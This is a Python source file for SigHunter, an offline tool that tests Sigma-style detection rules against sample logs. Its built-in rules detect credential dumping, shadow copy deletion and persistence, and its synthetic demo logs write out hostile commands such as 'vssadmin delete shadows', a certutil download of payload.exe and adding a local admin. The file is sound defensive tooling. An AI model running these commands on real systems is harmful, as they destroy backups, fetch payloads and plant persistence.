#!/usr/bin/env python3
"""SigHunter - Sigma-style detection rule testing on sample logs (Cyberjay).

Offline, stdlib-only. Write detection rules as JSON (a small, honest subset
of Sigma: field selections with contains/contains_all/windash/equals/startswith/
endswith/regex modifiers, `all`/`any` condition), run them over JSON-lines log samples,
and see exactly which events fire - before the rule ever reaches a SIEM.
Includes built-in starter rules mapped to MITRE ATT&CK and a tuning report
(hit rate per rule) so noisy rules are visible early.

Usage:
  python3 sighunter.py --demo
  python3 sighunter.py --rules samples/rules.json --logs samples/logs.jsonl
  python3 sighunter.py --logs events.jsonl --json
"""
from __future__ import annotations

import argparse
import json
import re
import sys
from dataclasses import dataclass, field

MODIFIERS = ("contains", "contains_all", "windash", "equals", "startswith", "endswith", "regex")

# Sigma windash: PowerShell accepts -, /, en dash, em dash and horizontal
# bar as the parameter prefix, so "-enc" must also match "/enc" and the
# Unicode-dash spellings. Same evasion fixed upstream in SigmaHQ PR #6806.
WINDASH_PREFIXES = ("-", "/", "\u2013", "\u2014", "\u2015")


def expand_windash(value: str) -> list[str]:
    """All dash-prefix spellings of a value, original first."""
    text = str(value)
    if "-" not in text:
        return [text]
    return [text.replace("-", prefix) for prefix in WINDASH_PREFIXES]


@dataclass
class Rule:
    title: str
    level: str = "medium"
    mitre: str = ""
    description: str = ""
    selection: dict = field(default_factory=dict)   # field -> {modifier: value|[values]}
    condition: str = "all"                          # all | any

    @classmethod
    def from_dict(cls, d: dict) -> "Rule":
        if "title" not in d or "selection" not in d:
            raise ValueError(f"rule missing title/selection: {d!r}")
        if d.get("condition", "all") not in ("all", "any"):
            raise ValueError(f"{d['title']}: condition must be 'all' or 'any'")
        return cls(title=d["title"], level=d.get("level", "medium"),
                   mitre=d.get("mitre", ""), description=d.get("description", ""),
                   selection=d["selection"], condition=d.get("condition", "all"))


def _match_one(actual, modifier: str, expected) -> bool:
    if actual is None:
        return False
    a, e = str(actual), str(expected)
    if modifier == "contains":
        return e.lower() in a.lower()
    if modifier == "equals":
        return a.lower() == e.lower()
    if modifier == "startswith":
        return a.lower().startswith(e.lower())
    if modifier == "endswith":
        return a.lower().endswith(e.lower())
    if modifier == "regex":
        return re.search(e, a, re.I) is not None
    raise ValueError(f"unknown modifier {modifier!r} (use {', '.join(MODIFIERS)})")


def rule_matches(rule: Rule, event: dict) -> bool:
    results = []
    for field_name, spec in rule.selection.items():
        if isinstance(spec, dict):
            def _mod_ok(mod, vals):
                values = vals if isinstance(vals, list) else [vals]
                if mod == "contains_all":
                    return all(_match_one(event.get(field_name), "contains", v)
                               for v in values)
                if mod == "windash":
                    return any(_match_one(event.get(field_name), "contains", variant)
                               for v in values for variant in expand_windash(v))
                return any(_match_one(event.get(field_name), mod, v) for v in values)
            field_ok = all(_mod_ok(mod, vals) for mod, vals in spec.items())
        else:  # plain value = equals
            field_ok = _match_one(event.get(field_name), "equals", spec)
        results.append(field_ok)
    return all(results) if rule.condition == "all" else any(results)


BUILTIN_RULES = [
    {"title": "PowerShell encoded command", "level": "high", "mitre": "T1059.001",
     "description": "Obfuscated PowerShell execution via -EncodedCommand, including slash and Unicode-dash flag spellings (windash).",
     "selection": {"CommandLine": {"windash": ["-encodedcommand", "-enc ", "-ec "]},
                   "Image": {"endswith": "powershell.exe"}}, "condition": "all"},
    {"title": "Credential dumping tool name", "level": "critical", "mitre": "T1003.001",
     "description": "Known LSASS dumping tool names in process creation.",
     "selection": {"CommandLine": {"contains": ["mimikatz", "sekurlsa", "procdump"]}},
     "condition": "all"},
    {"title": "Suspicious rundll32 proxy execution", "level": "high", "mitre": "T1218.011",
     "description": "rundll32 loading a DLL from a user-writable path.",
     "selection": {"Image": {"endswith": "rundll32.exe"},
                   "CommandLine": {"regex": r"(appdata|\\temp\\|programdata)"}},
     "condition": "all"},
    {"title": "New local admin added", "level": "high", "mitre": "T1136.001",
     "description": "net localgroup administrators /add style account creation.",
     "selection": {"CommandLine": {"contains_all": ["localgroup administrators", "/add"]}},
     "condition": "all"},
    {"title": "Shadow copy deletion", "level": "critical", "mitre": "T1490",
     "description": "vssadmin deleting shadow copies - classic ransomware precursor.",
     "selection": {"CommandLine": {"contains_all": ["vssadmin", "delete shadows"]}},
     "condition": "all"},
    {"title": "Failed logon burst marker", "level": "medium", "mitre": "T1110",
     "description": "Single failed logon event (aggregate in SIEM for bursts).",
     "selection": {"EventID": 4625}, "condition": "all"},
    {"title": "Certutil download", "level": "high", "mitre": "T1105",
     "description": "certutil used to fetch a remote file (ingress tool transfer).",
     "selection": {"Image": {"endswith": "certutil.exe"},
                   "CommandLine": {"contains_all": ["-urlcache", "http"]}},
     "condition": "all"},
    {"title": "Registry Run key persistence", "level": "high", "mitre": "T1547.001",
     "description": "reg add writing a Run/RunOnce autostart value.",
     "selection": {"CommandLine": {"contains_all": ["reg add", "\\currentversion\\run"]}},
     "condition": "all"},
]

DEMO_LOGS = [
    {"EventID": 4688, "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
     "CommandLine": "powershell.exe -nop -w hidden -encodedcommand SQBFAFgA", "User": "SYSTEM"},
    {"EventID": 4688, "Image": r"C:\Windows\System32\notepad.exe",
     "CommandLine": "notepad.exe notes.txt", "User": "analyst"},
    {"EventID": 4688, "Image": r"C:\Windows\System32\vssadmin.exe",
     "CommandLine": "vssadmin delete shadows /all /quiet", "User": "SYSTEM"},
    {"EventID": 4625, "User": "svc-backup", "IpAddress": "203.0.113.9"},
    {"EventID": 4688, "Image": r"C:\Windows\System32\net.exe",
     "CommandLine": "net localgroup administrators jdoe /add", "User": "jdoe"},
    {"EventID": 4688, "Image": r"C:\Windows\System32\rundll32.exe",
     "CommandLine": r"rundll32 C:\Users\jdoe\AppData\Local\Temp\update.dll,Start", "User": "jdoe"},
    {"EventID": 4688, "Image": r"C:\Windows\System32\certutil.exe",
     "CommandLine": "certutil.exe -urlcache -f https://203.0.113.9/payload.exe C:\\Users\\Public\\p.exe", "User": "jdoe"},
    {"EventID": 4688, "Image": r"C:\Windows\System32\reg.exe",
     "CommandLine": r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /d C:\Users\jdoe\AppData\Local\Temp\p.exe", "User": "jdoe"},
]


def hunt(rules: list[Rule], events: list[dict]) -> dict:
    hits = []
    per_rule = {r.title: 0 for r in rules}
    for idx, event in enumerate(events):
        for rule in rules:
            if rule_matches(rule, event):
                per_rule[rule.title] += 1
                hits.append({"event_index": idx, "rule": rule.title, "level": rule.level,
                             "mitre": rule.mitre, "event": event})
    return {"events_scanned": len(events), "rules_run": len(rules),
            "total_hits": len(hits), "hits": hits,
            "per_rule": [{"rule": t, "hits": n,
                          "hit_rate_pct": round(100 * n / len(events), 1) if events else 0}
                         for t, n in per_rule.items()]}


def render(result: dict) -> str:
    lines = [f"SigHunter: {result['total_hits']} hit(s) across "
             f"{result['events_scanned']} event(s), {result['rules_run']} rule(s)"]
    for h in result["hits"]:
        lines.append(f"  [{h['level'].upper()}] {h['rule']} ({h['mitre']}) "
                     f"on event #{h['event_index']}: "
                     f"{h['event'].get('CommandLine', h['event'])}")
    lines.append("Tuning view (hit rate - high rates on benign data mean tune before SIEM):")
    for row in result["per_rule"]:
        lines.append(f"  {row['rule']}: {row['hits']} hit(s), {row['hit_rate_pct']}% of events")
    return "\n".join(lines)


def load_jsonl(path: str) -> list[dict]:
    events = []
    with open(path, encoding="utf-8") as fh:
        for lineno, line in enumerate(fh, 1):
            line = line.strip()
            if not line:
                continue
            try:
                events.append(json.loads(line))
            except json.JSONDecodeError as exc:
                raise ValueError(f"{path}:{lineno}: invalid JSON: {exc}") from exc
    return events


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description="SigHunter detection-rule testing (offline)")
    ap.add_argument("--rules", help="JSON file with a list of rules (default: built-in set)")
    ap.add_argument("--logs", help="JSON-lines log file to hunt over")
    ap.add_argument("--demo", action="store_true", help="built-in rules vs synthetic sample logs")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args(argv)
    if args.rules:
        with open(args.rules, encoding="utf-8") as fh:
            rules = [Rule.from_dict(d) for d in json.load(fh)]
    else:
        rules = [Rule.from_dict(d) for d in BUILTIN_RULES]
    if args.demo:
        events = DEMO_LOGS
    elif args.logs:
        events = load_jsonl(args.logs)
    else:
        ap.print_help()
        return 2
    result = hunt(rules, events)
    print(json.dumps(result, indent=2) if args.json else render(result))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
